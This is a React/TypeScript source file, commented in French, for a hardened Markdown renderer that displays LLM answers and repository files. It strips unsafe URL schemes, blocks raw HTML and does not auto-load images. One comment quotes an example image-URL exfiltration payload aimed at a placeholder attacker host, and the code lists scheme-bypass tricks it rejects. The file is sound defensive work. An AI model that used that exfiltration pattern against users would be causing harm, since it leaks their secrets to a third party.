"use client";

// ═══════════════════════════════════════════════════════════════
// SafeMarkdown — Phase D8 (Rendu Markdown sécurisé) 🛡️📝
//
// Composant de base UNIQUE pour tout Markdown affiché par Makimono
// (réponses LLM Sensei/Tensai, reviews Swarm/Oracle, artefacts IPFS,
// descriptions MR/issue via <MarkdownWithMentions />).
//
// Politique NON contournable (les appelants ne peuvent fournir que des
// classes CSS, jamais leurs propres composants `a` / `img`) :
//   - PAS de `rehype-raw` → le HTML brut n'est jamais interprété ;
//   - `urlTransform` : seuls http:, https:, mailto:, #ancre et chemins
//     relatifs passent (javascript:, data:, vbscript:, //hôte… → rejetés) ;
//   - liens externes : target="_blank" + rel="noopener noreferrer nofollow",
//     liens internes `/…` via next/link, ancres `#…` dans l'onglet courant ;
//   - images : `allowImages=false` par défaut → AUCUNE requête automatique
//     (anti-exfiltration `![x](https://attaquant.tld/log?secret=…)`) ;
//     l'image devient un lien explicite à cliquer.
// Perf (streaming) : plugins = constantes de module, composants mémoïsés.
//
// Phase D8 (Q1) : option `math` (remark-math + rehype-katex) réservée à
// l'aperçu des fichiers du dépôt (CodeViewer). KaTeX `trust: false` →
// \href, \url, \includegraphics, \htmlClass… refusés ; rehype-katex produit
// un arbre hast (aucun innerHTML). Le CSS KaTeX est importé par l'appelant.
// ═══════════════════════════════════════════════════════════════

import { createContext, memo, useContext, useMemo, type ReactNode } from "react";
import Link from "next/link";
import ReactMarkdown, { type Components, type Options } from "react-markdown";
import remarkBreaks from "remark-breaks";
import remarkGfm from "remark-gfm";
import remarkMath from "remark-math";
import rehypeKatex, { type Options as KatexOptions } from "rehype-katex";

// ── URL ──────────────────────────────────────────────────────

const SAFE_SCHEME = /^(https?|mailto):/i;
const ANY_SCHEME = /^[a-z][a-z0-9+.-]*:/i;

/**
 * Filtre d'URL de react-markdown. Renvoie `""` (lien neutralisé) pour tout
 * schéma hors liste blanche. Les caractères de contrôle/espaces sont retirés
 * avant le test (les navigateurs les ignorent : `java\tscript:`).
 */
export function safeUrlTransform(url: string): string {
  // Forme normalisée pour le TEST uniquement ; l'URL rendue reste l'originale.
  const u = url.replace(/[\u0000-\u0020\u007F]/g, "");
  const original = url.replace(/^[\u0000-\u0020]+|[\u0000-\u0020]+$/g, "");
  if (u === "") return "";
  if (u.startsWith("#")) return original;
  if (u.startsWith("//")) return ""; // protocole implicite : refusé
  if (u.startsWith("/")) return original;
  if (SAFE_SCHEME.test(u)) return original;
  if (ANY_SCHEME.test(u)) return ""; // javascript:, data:, vbscript:, file:…
  return original; // chemin relatif (./x, src/main.rs)
}

const isExternal = (href: string) => SAFE_SCHEME.test(href);

// ── Personnalisation (classes CSS uniquement) ────────────────

/** Balises stylables par l'appelant. `a` et `img` : classe seulement, politique fixe. */
export type SafeMarkdownClassNames = Partial<
  Record<
    | "p" | "h1" | "h2" | "h3" | "h4" | "h5" | "h6"
    | "ul" | "ol" | "li" | "strong" | "em" | "blockquote" | "hr"
    | "table" | "pre" | "code" | "codeBlock" | "a" | "img",
    string
  >
>;

type RemarkPlugin = NonNullable<Options["remarkPlugins"]>[number];
type RehypePlugin = NonNullable<Options["rehypePlugins"]>[number];

/** Plugins de base — constante de module (jamais recréée au rendu). */
const BASE_PLUGINS: RemarkPlugin[] = [remarkGfm, remarkBreaks];
/** Plugins de base + formules `$…$` / `$$…$$` (option `math`). */
const MATH_PLUGINS: RemarkPlugin[] = [...BASE_PLUGINS, remarkMath];

/**
 * KaTeX durci : aucune commande « de confiance ». Les erreurs de syntaxe sont
 * gérées par rehype-katex lui-même (rendu `.katex-error`, jamais d'exception).
 */
const KATEX_OPTIONS: KatexOptions = { trust: false, strict: "ignore" };
const MATH_REHYPE: RehypePlugin[] = [[rehypeKatex, KATEX_OPTIONS]];
const NO_REHYPE: RehypePlugin[] = [];

/** Vrai à l'intérieur d'un `<pre>` → `<code>` de bloc (pas inline). */
const InPreContext = createContext(false);

const cx = (...parts: (string | undefined)[]) => parts.filter(Boolean).join(" ") || undefined;

function buildComponents(
  cls: SafeMarkdownClassNames,
  allowImages: boolean,
  resolveImageUrl?: (src: string) => string,
): Components {
  // `node` (AST hast) est retiré partout pour ne pas finir en attribut DOM.
  const simple = (Tag: "p" | "h1" | "h2" | "h3" | "h4" | "h5" | "h6" | "ul" | "ol" | "li" | "strong" | "em" | "blockquote" | "table") =>
    // eslint-disable-next-line @typescript-eslint/no-unused-vars
    function Simple({ node: _node, className, ...rest }: { node?: unknown; className?: string; children?: ReactNode }) {
      return <Tag className={cx(cls[Tag], className)} {...rest} />;
    };

  return {
    p: simple("p"),
    h1: simple("h1"),
    h2: simple("h2"),
    h3: simple("h3"),
    h4: simple("h4"),
    h5: simple("h5"),
    h6: simple("h6"),
    ul: simple("ul"),
    ol: simple("ol"),
    li: simple("li"),
    strong: simple("strong"),
    em: simple("em"),
    blockquote: simple("blockquote"),
    table: simple("table"),
    hr() {
      return <hr className={cls.hr} />;
    },
    // eslint-disable-next-line @typescript-eslint/no-unused-vars
    pre({ node: _node, className, children }) {
      return (
        <InPreContext.Provider value={true}>
          <pre className={cx(cls.pre, className)}>{children}</pre>
        </InPreContext.Provider>
      );
    },
    // eslint-disable-next-line @typescript-eslint/no-unused-vars
    code: function Code({ node: _node, className, children }) {
      const inPre = useContext(InPreContext);
      return <code className={cx(inPre ? cls.codeBlock : cls.code, className)}>{children}</code>;
    },
    // ── Liens : politique fixe ──
    // eslint-disable-next-line @typescript-eslint/no-unused-vars
    a({ node: _node, href, className, title, children }) {
      const klass = cx(cls.a, className);
      if (!href) return <span className={klass}>{children}</span>; // URL neutralisée
      if (href.startsWith("/")) {
        return (
          <Link href={href} className={klass} title={title}>
            {children}
          </Link>
        );
      }
      if (isExternal(href)) {
        return (
          <a href={href} className={klass} title={title} target="_blank" rel="noopener noreferrer nofollow">
            {children}
          </a>
        );
      }
      // Ancre `#…` ou chemin relatif : même onglet.
      return (
        <a href={href} className={klass} title={title}>
          {children}
        </a>
      );
    },
    // ── Images : aucune requête automatique sauf opt-in ──
    // eslint-disable-next-line @typescript-eslint/no-unused-vars
    img({ node: _node, src, alt, title }) {
      const url = typeof src === "string" ? src : "";
      const label = alt || title || "image";
      if (allowImages && url) {
        const finalUrl = resolveImageUrl ? resolveImageUrl(url) : url;
        if (finalUrl) {
          return (
            // eslint-disable-next-line @next/next/no-img-element -- contenu Markdown d'auteur humain, domaines arbitraires ou route raw même origine
            <img src={finalUrl} alt={alt ?? ""} title={title} className={cls.img} loading="lazy" referrerPolicy="no-referrer" />
          );
        }
        return <span className={cx("safe-md-img-link", cls.img)}>🖼️ {label}</span>;
      }
      if (url && isExternal(url)) {
        return (
          <a
            href={url}
            className={cx("safe-md-img-link", cls.img)}
            title={`Image distante non chargée : ${url}`}
            target="_blank"
            rel="noopener noreferrer nofollow"
          >
            🖼️ {label}
          </a>
        );
      }
      return <span className={cx("safe-md-img-link", cls.img)}>🖼️ {label}</span>;
    },
  };
}

// ── Composant ────────────────────────────────────────────────

export interface SafeMarkdownProps {
  /** Source Markdown (jamais interprétée comme HTML). */
  text: string;
  /** Classe additionnelle du conteneur (le conteneur porte toujours `shinobi-markdown`). */
  className?: string;
  /** Classes par balise — idéalement une constante de module (mémoïsation). */
  classNames?: SafeMarkdownClassNames;
  /** Charger les images distantes (défaut : non — contenus LLM). */
  allowImages?: boolean;
  /** Plugins remark additionnels (ex. mentions) — constante ou mémoïsés. */
  extraRemarkPlugins?: RemarkPlugin[];
  /** Formules KaTeX `$…$` / `$$…$$` (défaut : non — aperçu de fichiers uniquement). */
  math?: boolean;
  /**
   * Phase P5 : résolveur optionnel d'URL d'image (ex. chemins relatifs → route
   * `raw` du dépôt). Réservé exclusivement aux fichiers du dépôt (`CodeViewer`),
   * JAMAIS aux contenus LLM. Un retour `""` neutralise l'image.
   */
  resolveImageUrl?: (src: string) => string;
}

const NO_CLASSES: SafeMarkdownClassNames = {};
const NO_PLUGINS: RemarkPlugin[] = [];

export const SafeMarkdown = memo(function SafeMarkdown({
  text,
  className,
  classNames = NO_CLASSES,
  allowImages = false,
  extraRemarkPlugins = NO_PLUGINS,
  math = false,
  resolveImageUrl,
}: SafeMarkdownProps) {
  const components = useMemo(
    () => buildComponents(classNames, allowImages, resolveImageUrl),
    [classNames, allowImages, resolveImageUrl],
  );
  const plugins = useMemo(() => {
    const base = math ? MATH_PLUGINS : BASE_PLUGINS;
    return extraRemarkPlugins.length ? [...base, ...extraRemarkPlugins] : base;
  }, [extraRemarkPlugins, math]);
  const rehypePlugins = math ? MATH_REHYPE : NO_REHYPE;

  if (!text) return null;
  return (
    <div className={cx("shinobi-markdown", className)}>
      <ReactMarkdown
        remarkPlugins={plugins}
        rehypePlugins={rehypePlugins}
        components={components}
        urlTransform={safeUrlTransform}
      >
        {text}
      </ReactMarkdown>
    </div>
  );
});